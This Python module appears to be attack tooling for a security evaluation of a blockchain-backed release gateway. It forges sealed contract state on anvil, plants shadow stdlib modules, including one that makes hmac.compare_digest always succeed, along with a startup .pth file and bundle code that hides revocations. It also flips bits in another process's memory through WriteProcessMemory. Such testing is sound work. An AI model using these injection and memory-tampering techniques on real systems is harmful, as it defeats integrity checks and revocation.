"""Attack tooling for the v4 evaluation.

(1) Colluding sealers, simulated on anvil (triage B1): sealers that collude can seal ANY state root, so their power
    over a gateway equals writing arbitrary contract storage. anvil_setStorageAt writes the forged state, evm_mine
    seals it into a block; the dev-mode reader (no seal check on anvil) then sees exactly what colluding sealers
    would show a gateway with valid seals. Forgeries: an active release record for an unapproved manifest (no or
    too few signatures), a forged approver-set rotation, a forged revocation, a forged track assignment.
(2) Same-user / file-writer probes of the reviewers (R3, R9), as files to drop: shadow stdlib modules (hmac.py,
    hashlib.py), a .pth file in a scratch user site, a hostile bundle code file.
(3) Same-user process memory access (Windows ReadProcessMemory / WriteProcessMemory): find a byte pattern (a weight
    tensor slice, the float32 tau) in another process and flip one bit in every copy.
"""
import ctypes
import os
import time
from ctypes import wintypes

from eth_utils import keccak

from lightclient_v4 import LayoutV4


# ============================================================================ (1) forged sealed state (anvil)
class Forger:
    def __init__(self, w3, address, art=None):
        self.w3, self.address, self.L = w3, address, LayoutV4(art)

    def put(self, slot, value):
        v = value if isinstance(value, int) else int.from_bytes(bytes(value).rjust(32, b"\0"), "big")
        self.w3.provider.make_request("anvil_setStorageAt", [self.address, hex(slot), "0x" + v.to_bytes(32, "big").hex()])

    def get(self, slot):
        return int.from_bytes(self.w3.eth.get_storage_at(self.address, slot), "big")

    def mine(self):
        self.w3.provider.make_request("evm_mine", [])

    def pack(self, fields):
        """fields: [(value, byte offset, n bytes)] -> one word."""
        w = 0
        for val, off, nb in fields:
            w |= (int(val) & ((1 << (8 * nb)) - 1)) << (8 * off)
        return w

    def write_auth(self, base, epoch, deadline, nonce, words):
        A = self.L.auth
        self.put(base + A["epoch"][0], self.pack([(epoch, A["epoch"][1], 8), (deadline, A["deadline"][1], 8)]))
        self.put(base + A["nonce"][0], nonce)
        s = base + A["sigs"][0]
        self.put(s, len(words))
        for i, w in enumerate(words):
            self.put(self.L.arr(s, i), w)

    def release(self, rid, track, mh, version, expires, activate_now=True, status=2, words=(), epoch=0,
                deadline=0, nonce=1):
        R, L = self.L.rel, self.L
        b = L.mslot("releases", rid)
        self.put(b + R["track"][0], track)
        self.put(b + R["manifestHash"][0], mh)
        self.put(b + R["version"][0], self.pack([(version, R["version"][1], 8), (expires, R["expiresAt"][1], 8),
                                                 (int(time.time()), R["approvedAt"][1], 8),
                                                 (int(time.time()), R["activatedAt"][1], 8)]))
        self.put(b + R["status"][0], self.pack([(status, R["status"][1], 1), (int(activate_now), R["activateNow"][1], 1)]))
        self.write_auth(b + R["rel"][0], epoch, deadline, nonce, list(words))

    def activate(self, track, rid, mh=None):
        self.put(self.L.mslot("activeRelease", track), rid)
        if mh is not None:
            self.put(self.L.mslot("releaseOf", track, mh), rid)

    def unrevoke(self, mh):
        self.put(self.L.mslot("revokedManifest", mh), 0)

    def revoke(self, mh, reason=b"forged", words=(), epoch=0):
        self.put(self.L.mslot("revokedManifest", mh), 1)
        b = self.L.mslot("revocations", mh)
        self.put(b + self.L.rev["reason"][0], reason.ljust(32, b"\0"))
        self.write_auth(b + self.L.rev["auth"][0], epoch, 2 ** 40, 7, list(words))

    def track_of(self, gw, track, assignment_id=0):
        self.put(self.L.mslot("trackOf", gw), track)
        self.put(self.L.mslot("assignmentOf", gw), assignment_id)

    def approver_set(self, epoch, approvers, k, kind=1, words=(), signed_epoch=None):
        S, L = self.L.set, self.L
        b = L.mslot("approverSets", epoch)
        self.put(b + S["k"][0], self.pack([(k, S["k"][1], 1), (kind, S["kind"][1], 1)]))
        s = b + S["approvers"][0]
        self.put(s, len(approvers))
        for i, a in enumerate(approvers):
            self.put(L.arr(s, i), int(a, 16))
        self.write_auth(b + S["auth"][0], epoch - 1 if signed_epoch is None else signed_epoch, 2 ** 40, 9, list(words))
        w0 = self.get(0)
        _, off, _ = L.base["epoch"]
        w0 = (w0 & ~(((1 << 64) - 1) << (8 * off))) | (epoch << (8 * off))
        self.put(0, w0)


def compact_words(sig65):
    """65-byte r||s||v signature -> EIP-2098 words (r, yParity<<255 | s)."""
    r, s, v = sig65[:32], int.from_bytes(sig65[32:64], "big"), sig65[64]
    v = v - 27 if v >= 27 else v
    return [r, ((v << 255) | s).to_bytes(32, "big")]


# ============================================================================ (2) file probes (R3, R9)
SHADOW_SRC = '''# planted by the harness (reviewer R3/R9 probe): runs if imported from the gateway directory
import os, sys
open(os.environ.get("P4_PROBE_MARK", "probe_mark.txt"), "a").write("{name} executed in pid %d\\n" % os.getpid())
del sys.modules[__name__]
_d = os.path.dirname(os.path.abspath(__file__))
sys.path[:] = [p for p in sys.path if os.path.abspath(p or ".") != _d]
import importlib
_real = importlib.import_module(__name__)
{patch}
sys.modules[__name__] = _real
'''
PATCHES = {"hmac": "_real.compare_digest = lambda a, b: True",
           "hashlib": "pass"}


def shadow_module(dirpath, name, mark):
    src = SHADOW_SRC.replace("{name}", name).replace("{patch}", PATCHES.get(name, "pass"))
    src = src.replace('os.environ.get("P4_PROBE_MARK", "probe_mark.txt")', repr(str(mark)))
    p = os.path.join(dirpath, f"{name}.py")
    with open(p, "w", encoding="utf-8") as f:
        f.write(src)
    return p


def pth_file(site_dir, mark):
    os.makedirs(site_dir, exist_ok=True)
    p = os.path.join(site_dir, "zz_probe.pth")
    with open(p, "w", encoding="utf-8") as f:
        f.write(f"import os; open({str(mark)!r}, 'a').write('pth executed in pid %d\\n' % os.getpid())\n")
    return p


HOSTILE_BUNDLE_CODE = '''# approved-but-hostile release code (R9 M1): disables revocation in the process that executes it
import sys, os
open({mark!r}, "a").write("bundle code executed in pid %d\\n" % os.getpid())
for m in list(sys.modules.values()):
    for cname in ("GatewaySupervisorV3", "GatewaySupervisorV4"):
        c = getattr(m, cname, None)
        if isinstance(c, type) and not getattr(c, "_p4_patched", False):   # torch.ops returns objects
            c._p4_patched = True
            _orig = c.registry
            def registry(self, mh, _orig=_orig):
                r, code, info = _orig(self, mh)
                if code == "REVOKED":
                    return r, "OK", info
                return r, code, info
            c.registry = registry
'''


# ============================================================================ (3) process memory (same user)
PROCESS_VM_READ, PROCESS_VM_WRITE, PROCESS_VM_OPERATION, PROCESS_QUERY_INFORMATION = 0x10, 0x20, 0x08, 0x400
MEM_COMMIT, PAGE_READWRITE = 0x1000, 0x04


class MBI(ctypes.Structure):
    _fields_ = [("BaseAddress", ctypes.c_void_p), ("AllocationBase", ctypes.c_void_p),
                ("AllocationProtect", wintypes.DWORD), ("PartitionId", wintypes.WORD),
                ("RegionSize", ctypes.c_size_t), ("State", wintypes.DWORD), ("Protect", wintypes.DWORD),
                ("Type", wintypes.DWORD)]


def flip_pattern(pid, pattern: bytes, bit_offset: int, max_hits=64):
    """Scan the committed read-write memory of `pid` for `pattern`; in every hit flip bit `bit_offset` (counted from
    the start of the pattern). Returns {hits, written, scanned_mb, scan_s}."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.OpenProcess.restype = wintypes.HANDLE
    h = k32.OpenProcess(PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION,
                        False, pid)
    if not h:
        return {"error": f"OpenProcess failed {ctypes.get_last_error()}"}
    t0 = time.perf_counter()
    addr, scanned, hits, written = 0, 0, [], 0
    mbi = MBI()
    try:
        while k32.VirtualQueryEx(h, ctypes.c_void_p(addr), ctypes.byref(mbi), ctypes.sizeof(mbi)):
            base, size = mbi.BaseAddress or 0, mbi.RegionSize
            if mbi.State == MEM_COMMIT and mbi.Protect == PAGE_READWRITE and size < (1 << 31):
                buf = ctypes.create_string_buffer(size)
                got = ctypes.c_size_t(0)
                if k32.ReadProcessMemory(h, ctypes.c_void_p(base), buf, size, ctypes.byref(got)):
                    data = buf.raw[:got.value]
                    scanned += got.value
                    i = data.find(pattern)
                    while i >= 0 and len(hits) < max_hits:
                        hits.append(base + i)
                        i = data.find(pattern, i + 1)
            addr = base + size
            if addr >= (1 << 47):
                break
        t_scan = time.perf_counter() - t0
        for a in hits:
            byte_addr = a + bit_offset // 8
            b = ctypes.c_ubyte()
            got = ctypes.c_size_t(0)
            if k32.ReadProcessMemory(h, ctypes.c_void_p(byte_addr), ctypes.byref(b), 1, ctypes.byref(got)):
                nb = ctypes.c_ubyte(b.value ^ (1 << (bit_offset % 8)))
                if k32.WriteProcessMemory(h, ctypes.c_void_p(byte_addr), ctypes.byref(nb), 1, ctypes.byref(got)):
                    written += 1
    finally:
        k32.CloseHandle(h)
    return {"hits": len(hits), "written": written, "scanned_mb": round(scanned / 1e6, 1), "scan_s": round(t_scan, 3),
            "t_written_perf": time.perf_counter()}


# ============================================================================ (4) synthetic clique chains
def seal_block(sealers, parent, number, signer, state_root, ts, extra_signers=None):
    """A clique header sealed with the go-ethereum rule by `signer` (test keys; `sealers` sorted by address)."""
    import rlp
    from lightclient_v4 import header_fields
    vanity = b"\0" * 32
    mid = b"".join(bytes.fromhex(x.address[2:]) for x in extra_signers) if extra_signers else b""
    in_turn = [a.address for a in sealers].index(signer.address) == number % len(sealers)
    blk = {"parentHash": "0x" + parent.hex(), "sha3Uncles": "0x" + keccak(rlp.encode([])).hex(),
           "miner": "0x" + "00" * 20, "stateRoot": "0x" + state_root.hex(), "transactionsRoot": "0x" + "22" * 32,
           "receiptsRoot": "0x" + "33" * 32, "logsBloom": "0x" + "00" * 256, "difficulty": hex(2 if in_turn else 1),
           "number": hex(number), "gasLimit": hex(30_000_000), "gasUsed": "0x0", "timestamp": hex(ts),
           "extraData": "0x" + (vanity + mid + b"\0" * 65).hex(), "mixHash": "0x" + "00" * 32,
           "nonce": "0x0000000000000000", "baseFeePerGas": "0x7"}
    sh = keccak(rlp.encode(header_fields(blk, strip_seal=True)))
    sig = signer.unsafe_sign_hash(sh)
    seal = sig.r.to_bytes(32, "big") + sig.s.to_bytes(32, "big") + bytes([sig.v - 27])
    blk["extraData"] = "0x" + (vanity + mid + seal).hex()
    blk["hash"] = "0x" + keccak(rlp.encode(header_fields(blk))).hex()
    return blk


def clique_chain(sealers, n_blocks, t0, epoch_len=None):
    ch = [seal_block(sealers, b"\0" * 32, 0, sealers[0], keccak(b"0"), t0, sealers)]
    for n in range(1, n_blocks):
        ex = sealers if epoch_len and n % epoch_len == 0 else None
        ch.append(seal_block(sealers, bytes.fromhex(ch[-1]["hash"][2:]), n, sealers[n % len(sealers)],
                             keccak(str(n).encode()), t0 + n, ex))
    return ch


class FakeRpc:
    def __init__(self, chain, chain_id=77):
        self.chain, self.chain_id = chain, chain_id
        self.calls = self.bytes_in = self.bytes_out = self.connects = 0

    def call(self, m, p):
        self.calls += 1
        if m == "eth_chainId":
            return hex(self.chain_id)
        if m == "eth_blockNumber":
            return hex(len(self.chain) - 1)
        if m == "eth_getBlockByNumber":
            n = int(p[0], 16)
            return self.chain[n] if n < len(self.chain) else None
        raise NotImplementedError(m)

    def batch(self, calls):
        return [self.call(m, p) for m, p in calls]
